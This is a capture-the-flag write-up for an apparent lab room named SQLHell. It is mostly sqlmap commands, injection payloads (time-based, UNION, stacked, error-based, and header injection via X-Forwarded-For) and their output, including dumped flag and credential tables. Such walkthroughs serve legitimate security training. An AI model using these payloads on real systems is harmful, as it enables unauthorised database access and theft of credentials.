# SQLHell
![1](1.png)
![2](2.png)

# solution
## port 80 - website
![3](3.png)
![4](4.png)
![5](5.png)
![6](6.png)
![7](7.png)

`login, register, user and post` these are basic pages.
while register is closed, which is being told with alert script in html code.
![8](8.png)
![10](10.png)

And also while there also username check js on pages.
![9](9.png)

```
/register/user-check?username=test
```


Then start sql injection.
## /login
We gonna start with login page, with burp intruder
![11](11.png)

we got our first flag.
then use sqlmap on it,
```
*] starting @ 11:22:43 /2026-09-09/

[11:22:43] [INFO] parsing HTTP request from 'login.sqli'
[11:22:43] [INFO] resuming back-end DBMS 'mysql' 
[11:22:43] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: username (POST)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: username=test' AND (SELECT 1668 FROM (SELECT(SLEEP(5)))SyRt) AND 'cvjl'='cvjl&password=test
---
[11:22:43] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Nginx 1.18.0
back-end DBMS: MySQL >= 5.0.12
[11:22:43] [INFO] fetching database names
[11:22:43] [INFO] fetching number of databases
[11:22:43] [WARNING] time-based comparison requires larger statistical model, please wait.............................. (done)                                                               
do you want sqlmap to try to optimize value(s) for DBMS delay responses (option '--time-sec')? [Y/n] y
[11:22:57] [WARNING] it is very important to not stress the network connection during usage of time-based payloads to prevent potential disruptions 
2
[11:23:03] [INFO] retrieved: 
[11:23:08] [INFO] adjusting time delay to 1 second due to good response times
information_schema
[11:24:10] [INFO] retrieved: sqhell_2
available databases [2]:
[*] information_schema
[*] sqhell_2
```

and let's check data of sqhell_2 database,
but no flag.

## /user
using sqlmap on it,
```
sqlmap identified the following injection point(s) with a total of 74 HTTP(s) requests:
---
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1 AND 5824=5824

    Type: stacked queries
    Title: MySQL >= 5.0.12 stacked queries (comment)
    Payload: id=1;SELECT SLEEP(5)#

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: id=1 AND (SELECT 7671 FROM (SELECT(SLEEP(5)))AcVs)

    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: id=-6333 UNION ALL SELECT CONCAT(0x71627a7171,0x765446535975664a4b56586343785275435069754a5a4c415161527251724f4d474c5451676a4171,0x716a767a71),NULL,NULL-- -
---
[10:47:43] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Nginx 1.18.0
back-end DBMS: MySQL >= 5.0.12
```

and found 4 types of sql injection., then try to get details about all databases,
```
[10:50:32] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Nginx 1.18.0
back-end DBMS: MySQL >= 5.0.12
[10:50:32] [INFO] fetching database names
[10:50:32] [WARNING] reflective value(s) found and filtering out
available databases [2]:
[*] information_schema
[*] sqhell_4
```

Next, data of `sqhell_4`.
```
[10:52:02] [INFO] fetching tables for database: 'sqhell_4'
[10:52:02] [WARNING] reflective value(s) found and filtering out
Database: sqhell_4
[1 table]
+-------+
| users |
+-------+
```

next `user` table data,
```
[10:52:51] [INFO] fetching columns for table 'users' in database 'sqhell_4'
[10:52:51] [WARNING] reflective value(s) found and filtering out
[10:52:51] [INFO] fetching entries for table 'users' in database 'sqhell_4'
Database: sqhell_4
Table: users
[1 entry]
+----+----------+----------+
| id | password | username |
+----+----------+----------+
| 1  | password | admin    |
+----+----------+----------+
```

so contain nothing. But how is this possible that there is no data, while it's also not showing data about user posts.
so, start checking `infomation_schema` as i db name is correct but data is not showing,
```
$sqlmap -r user.sqli -D information_schema --tables

[13:08:36] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Nginx 1.18.0
back-end DBMS: MySQL >= 5.0.12
[13:08:36] [INFO] fetching tables for database: 'information_schema'
[13:08:36] [WARNING] reflective value(s) found and filtering out
Database: information_schema
[79 tables]
+---------------------------------------+
| ADMINISTRABLE_ROLE_AUTHORIZATIONS     |
| APPLICABLE_ROLES                      |
| CHARACTER_SETS                        |
| CHECK_CONSTRAINTS                     |
| COLLATIONS                            |
| COLLATION_CHARACTER_SET_APPLICABILITY |
| COLUMNS_EXTENSIONS                    |
| COLUMN_PRIVILEGES                     |
| COLUMN_STATISTICS                     |
| ENABLED_ROLES                         |
| FILES                                 |
| INNODB_BUFFER_PAGE                    |
| INNODB_BUFFER_PAGE_LRU                |
| INNODB_BUFFER_POOL_STATS              |
| INNODB_CACHED_INDEXES                 |
| INNODB_CMP                            |
| INNODB_CMPMEM                         |
| INNODB_CMPMEM_RESET                   |
| INNODB_CMP_PER_INDEX                  |
| INNODB_CMP_PER_INDEX_RESET            |
| INNODB_CMP_RESET                      |
| INNODB_COLUMNS                        |
| INNODB_DATAFILES                      |
| INNODB_FIELDS                         |
| INNODB_FOREIGN                        |
| INNODB_FOREIGN_COLS                   |
| INNODB_FT_BEING_DELETED               |
| INNODB_FT_CONFIG                      |
| INNODB_FT_DEFAULT_STOPWORD            |
| INNODB_FT_DELETED                     |
| INNODB_FT_INDEX_CACHE                 |
| INNODB_FT_INDEX_TABLE                 |
| INNODB_INDEXES                        |
| INNODB_METRICS                        |
| INNODB_SESSION_TEMP_TABLESPACES       |
| INNODB_TABLES                         |
| INNODB_TABLESPACES                    |
| INNODB_TABLESPACES_BRIEF              |
| INNODB_TABLESTATS                     |
| INNODB_TEMP_TABLE_INFO                |
| INNODB_TRX                            |
| INNODB_VIRTUAL                        |
| KEYWORDS                              |
| KEY_COLUMN_USAGE                      |
| OPTIMIZER_TRACE                       |
| PARAMETERS                            |
| PROFILING                             |
| REFERENTIAL_CONSTRAINTS               |
| RESOURCE_GROUPS                       |
| ROLE_COLUMN_GRANTS                    |
| ROLE_ROUTINE_GRANTS                   |
| ROLE_TABLE_GRANTS                     |
| ROUTINES                              |
| SCHEMATA                              |
| SCHEMATA_EXTENSIONS                   |
| SCHEMA_PRIVILEGES                     |
| STATISTICS                            |
| ST_GEOMETRY_COLUMNS                   |
| ST_SPATIAL_REFERENCE_SYSTEMS          |
| ST_UNITS_OF_MEASURE                   |
| TABLESPACES                           |
| TABLESPACES_EXTENSIONS                |
| TABLES_EXTENSIONS                     |
| TABLE_CONSTRAINTS                     |
| TABLE_CONSTRAINTS_EXTENSIONS          |
| TABLE_PRIVILEGES                      |
| USER_ATTRIBUTES                       |
| USER_PRIVILEGES                       |
| VIEWS                                 |
| VIEW_ROUTINE_USAGE                    |
| VIEW_TABLE_USAGE                      |
| COLUMNS                               |
| ENGINES                               |
| EVENTS                                |
| PARTITIONS                            |
| PLUGINS                               |
| PROCESSLIST                           |
| TABLES                                |
| TRIGGERS                              |
+---------------------------------------+
```

so continue to check, `sqlmap -u "http://10.49.128.46/user?id=1" --technique=U --level=5`
i tried many others but no flag was found here. Then try nested injection here,
but failed then try to get hint.
![17](17.png)

it say do union and use this, `NULL,flag,NULL`


sqlmap -u "http://10.49.154.231/user?id=1" --batch --columns -D sqhell_4 -T users 

sqlmap -u "http://10.49.154.231/user?id=-1 UNION SELECT username, password, NULL FROM users-- -"

## /post
again use of sqlmap,
```
sqlmap identified the following injection point(s) with a total of 49 HTTP(s) requests:
---
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1 AND 1692=1692

    Type: error-based
    Title: MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)
    Payload: id=1 AND EXTRACTVALUE(4982,CONCAT(0x5c,0x7176766271,(SELECT (ELT(4982=4982,1))),0x716b6a7671))

    Type: stacked queries
    Title: MySQL >= 5.0.12 stacked queries (comment)
    Payload: id=1;SELECT SLEEP(5)#

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: id=1 AND (SELECT 4464 FROM (SELECT(SLEEP(5)))ajff)

    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: id=-5527 UNION ALL SELECT NULL,NULL,CONCAT(0x7176766271,0x4d6371494e425a42735746714d44497748634271487754557545477878736a727748737265597979,0x716b6a7671),NULL-- -
---
[10:57:02] [INFO] the back-end DBMS is MySQL
[10:57:02] [WARNING] potential permission problems detected ('command denied')
web server operating system: Linux Ubuntu
web application technology: Nginx 1.18.0
back-end DBMS: MySQL >= 5.1
```

and databases are,
```
[10:57:33] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Nginx 1.18.0
back-end DBMS: MySQL >= 5.1
[10:57:33] [INFO] fetching database names
[10:57:33] [WARNING] reflective value(s) found and filtering out
available databases [2]:
[*] information_schema
[*] sqhell_5
```

and then `sqhell_5` database has tables,
```
[10:58:22] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Nginx 1.18.0
back-end DBMS: MySQL >= 5.1
[10:58:22] [INFO] fetching tables for database: 'sqhell_5'
[10:58:22] [WARNING] reflective value(s) found and filtering out
Database: sqhell_5
[3 tables]
+-------+
| flag  |
| posts |
| users |
+-------+
```

and take data of those tables,
```
[10:59:31] [INFO] fetching tables for database: 'sqhell_5'
[10:59:31] [INFO] fetching columns for table 'flag' in database 'sqhell_5'
[10:59:31] [WARNING] reflective value(s) found and filtering out
[10:59:31] [INFO] fetching entries for table 'flag' in database 'sqhell_5'
Database: sqhell_5
Table: flag
[1 entry]
+----+---------------------------------------------+
| id | flag                                        |
+----+---------------------------------------------+
| 1  | THM{FLAG5:} |
+----+---------------------------------------------+

[10:59:31] [INFO] table 'sqhell_5.flag' dumped to CSV file '/home/mayomacam/.local/share/sqlmap/output/10.49.187.207/dump/sqhell_5/flag.csv'
[10:59:31] [INFO] fetching columns for table 'posts' in database 'sqhell_5'
[10:59:31] [INFO] fetching entries for table 'posts' in database 'sqhell_5'
Database: sqhell_5
Table: posts
[2 entries]
+----+---------+-------------+---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+
| id | user_id | name        | content                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 |
+----+---------+-------------+---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+
| 1  | 1       | First Post  | Lorem ipsum dolor sit amet, consectetur adipiscing elit. In id mollis quam. Quisque quis enim eu velit dapibus dignissim quis id dolor. Sed volutpat, magna ut venenatis egestas, diam velit hendrerit nisl, ac suscipit lacus tortor ut nisi. Vestibulum finibus leo vitae consectetur cursus. Integer ut urna nulla. Ut vulputate imperdiet consequat. Sed et est maximus, porta lectus eget, lacinia ligula. Sed tristique odio id eleifend cursus.                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  |
| 2  | 1       | Second Post | Etiam sit amet est in lacus ullamcorper luctus. Aliquam erat volutpat. Aliquam diam enim, consequat eget dui nec, congue porta enim. Integer venenatis dignissim erat, non elementum ante tincidunt a. Proin congue faucibus odio, at condimentum nibh hendrerit a. Sed posuere venenatis nisi, et laoreet lectus accumsan nec. Aenean sagittis eget tellus vitae volutpat. Praesent lobortis nulla eget urna aliquam, vel viverra enim pharetra. Nullam ac mauris eu erat dictum varius. Nam nulla ipsum, pretium feugiat luctus vel, condimentum et sapien. Nullam auctor pharetra volutpat. Fusce odio orci, pretium eget ligula sit amet, finibus elementum lectus. Etiam scelerisque imperdiet justo non luctus. Phasellus imperdiet odio venenatis, tempus erat eu, ultrices nisl. Morbi suscipit blandit nunc, nec accumsan elit convallis a. Donec gravida, diam sed elementum auctor, enim magna faucibus dui, a pharetra diam dui sed sapien. |
+----+---------+-------------+---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+

[10:59:31] [INFO] table 'sqhell_5.posts' dumped to CSV file '/home/mayomacam/.local/share/sqlmap/output/10.49.187.207/dump/sqhell_5/posts.csv'
[10:59:31] [INFO] fetching columns for table 'users' in database 'sqhell_5'
[10:59:31] [INFO] fetching entries for table 'users' in database 'sqhell_5'
Database: sqhell_5
Table: users
[1 entry]
+----+----------+----------+
| id | password | username |
+----+----------+----------+
| 1  | password | admin    |
+----+----------+----------+
```

and got flag5.

## /register
Again using sqlmap,
```
sqlmap identified the following injection point(s) with a total of 97 HTTP(s) requests:
---
Parameter: username (GET)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: username=test' AND (SELECT 4118 FROM (SELECT(SLEEP(5)))gJXN) AND 'iEnQ'='iEnQ
---
[11:02:08] [INFO] the back-end DBMS is MySQL
[11:02:08] [WARNING] it is very important to not stress the network connection during usage of time-based payloads to prevent potential disruptions 
web server operating system: Linux Ubuntu
web application technology: Nginx 1.18.0
back-end DBMS: MySQL >= 5.0.12
```

and databases are,
```
[11:03:33] [INFO] parsing HTTP request from 'register.sqli'
[11:03:34] [INFO] resuming back-end DBMS 'mysql' 
[11:03:34] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: username (GET)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: username=test' AND (SELECT 4118 FROM (SELECT(SLEEP(5)))gJXN) AND 'iEnQ'='iEnQ
---
[11:03:34] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Nginx 1.18.0
back-end DBMS: MySQL >= 5.0.12
[11:03:34] [INFO] fetching database names
[11:03:34] [INFO] fetching number of databases
[11:03:34] [WARNING] time-based comparison requires larger statistical model, please wait.............................. (done)                                                               
do you want sqlmap to try to optimize value(s) for DBMS delay responses (option '--time-sec')? [Y/n] y
[11:03:45] [WARNING] it is very important to not stress the network connection during usage of time-based payloads to prevent potential disruptions 
2
[11:03:50] [INFO] retrieved: 
[11:03:55] [INFO] adjusting time delay to 1 second due to good response times
information_schema
[11:04:58] [INFO] retrieved: sqhell_3
available databases [2]:
[*] information_schema
[*] sqhell_3
```

and for flag3.
```
[11:07:37] [INFO] fetching entries for table 'flag' in database 'sqhell_3'
[11:07:37] [INFO] fetching number of entries for table 'flag' in database 'sqhell_3'
[11:07:37] [INFO] retrieved: 1
[11:07:39] [WARNING] (case) time-based comparison requires reset of statistical model, please wait.............................. (done)                                                      
THM{FLAG3:}
[11:10:17] [INFO] retrieved: 1
Database: sqhell_3
Table: flag
[1 entry]
+----+---------------------------------------------+
| id | flag                                        |
+----+---------------------------------------------+
| 1  | THM{FLAG3:} |
+----+---------------------------------------------+

[11:10:20] [INFO] table 'sqhell_3.flag' dumped to CSV file '/home/mayomacam/.local/share/sqlmap/output/10.49.187.207/dump/sqhell_3/flag.csv'
[11:10:20] [INFO] fetching columns for table 'users' in database 'sqhell_3'
[11:10:20] [INFO] retrieved: 3
[11:10:23] [INFO] retrieved: id
[11:10:30] [INFO] retrieved: username
[11:10:55] [INFO] retrieved: password
[11:11:24] [INFO] fetching entries for table 'users' in database 'sqhell_3'
[11:11:24] [INFO] fetching number of entries for table 'users' in database 'sqhell_3'
[11:11:24] [INFO] retrieved: 1
[11:11:27] [WARNING] (case) time-based comparison requires reset of statistical model, please wait.............................. (done)                                                      
1
[11:11:31] [INFO] retrieved: icantrememberthispasswordcanyou
[11:13:13] [INFO] retrieved: admin
Database: sqhell_3
Table: users
[1 entry]
+----+---------------------------------+----------+
| id | password                        | username |
+----+---------------------------------+----------+
| 1  | icantrememberthispasswordcanyou | admin    |
+----+---------------------------------+----------+
```

## nmap
```
$nmap -p- -A 10.49.187.207
Starting Nmap 7.95 ( https://nmap.org ) at 2026-09-09 11:55 IST
Nmap scan report for 10.49.187.207
Host is up (0.041s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 9c:14:03:59:38:b0:e7:72:29:ba:04:af:17:3e:05:bb (RSA)
|   256 a1:6c:31:3e:72:ed:ed:13:38:3d:a8:d4:15:c8:7c:21 (ECDSA)
|_  256 bc:1f:77:0c:e5:78:d3:53:e6:82:3f:13:20:33:4f:52 (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Home
|_http-server-header: nginx/1.18.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 32.28 seconds
```

## flag2 - with hint - /terms-and-conditions
by taking hint know that this is header based sql injection.
![12](12.png)

```
GET /terms-and-conditions HTTP/1.1
Host: 10.49.178.1
Accept-Language: en-GB,en;q=0.9
Upgrade-Insecure-Requests: 1
X-Forwarded-For: 127.0.0.1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://10.49.178.1/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
```

by adding `*` to `X-Forwarded-For: 127.0.0.1` this, can run sqlmap.
```
sqlmap -u "https://example.com" -H "X-Forwarded-For: 127.0.0.1*" --level 5
or
sqlmap -r request.txt --level 5 --risk 3
```

and it is vulnerable,
```
custom) HEADER parameter 'X-Forwarded-For #1*' is vulnerable. Do you want to keep testing the others (if any)? [y/N] n
sqlmap identified the following injection point(s) with a total of 3861 HTTP(s) requests:
---
Parameter: X-Forwarded-For #1* ((custom) HEADER)
    Type: stacked queries
    Title: MySQL >= 5.0.12 stacked queries (comment)
    Payload: 127.0.0.1';SELECT SLEEP(5)#
---
[12:49:10] [INFO] the back-end DBMS is MySQL
[12:49:10] [WARNING] it is very important to not stress the network connection during usage of time-based payloads to prevent potential disruptions 
web server operating system: Linux Ubuntu
web application technology: Nginx 1.18.0
back-end DBMS: MySQL >= 5.0.12
```

and got database details,
```
[12:49:55] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Nginx 1.18.0
back-end DBMS: MySQL >= 5.0.12
[12:49:55] [INFO] fetching database names
[12:49:55] [INFO] fetching number of databases
[12:49:55] [WARNING] time-based comparison requires larger statistical model, please wait.............................. (done)                                                               
do you want sqlmap to try to optimize value(s) for DBMS delay responses (option '--time-sec')? [Y/n] y
[12:50:04] [WARNING] it is very important to not stress the network connection during usage of time-based payloads to prevent potential disruptions 
2
[12:50:10] [INFO] retrieved: 
[12:50:17] [INFO] adjusting time delay to 1 second due to good response times
information_schema
[12:51:19] [INFO] retrieved: sqhell_1
available databases [2]:
[*] information_schema
[*] sqhell_1
```

and tables and there data are;
```
[12:58:32] [INFO] retrieved: 1
[12:58:34] [WARNING] (case) time-based comparison requires reset of statistical model, please wait.............................. (done)                                                      
THM{FLAG2:}
[13:01:04] [INFO] retrieved: 1
Database: sqhell_1
Table: flag
[1 entry]
+----+---------------------------------------------+
| id | flag                                        |
+----+---------------------------------------------+
| 1  | THM{FLAG2:} |
+----+---------------------------------------------+

[13:01:07] [INFO] table 'sqhell_1.flag' dumped to CSV file '/home/mayomacam/.local/share/sqlmap/output/10.49.178.1/dump/sqhell_1/flag.csv'
[13:01:07] [INFO] fetching columns for table 'hits' in database 'sqhell_1'
[13:01:07] [INFO] retrieved: 3
[13:01:10] [INFO] retrieved: count
[13:01:30] [INFO] retrieved: id
[13:01:37] [INFO] retrieved: ip
[13:01:46] [INFO] fetching entries for table 'hits' in database 'sqhell_1'
[13:01:46] [INFO] fetching number of entries for table 'hits' in database 'sqhell_1'
[13:01:46] [INFO] retrieved: 0
[13:01:47] [WARNING] table 'hits' in database 'sqhell_1' appears to be empty
Database: sqhell_1
Table: hits
[0 entries]
+----+----+---------+
| id | ip | count   |
+----+----+---------+
+----+----+---------+
```

and got flag2.




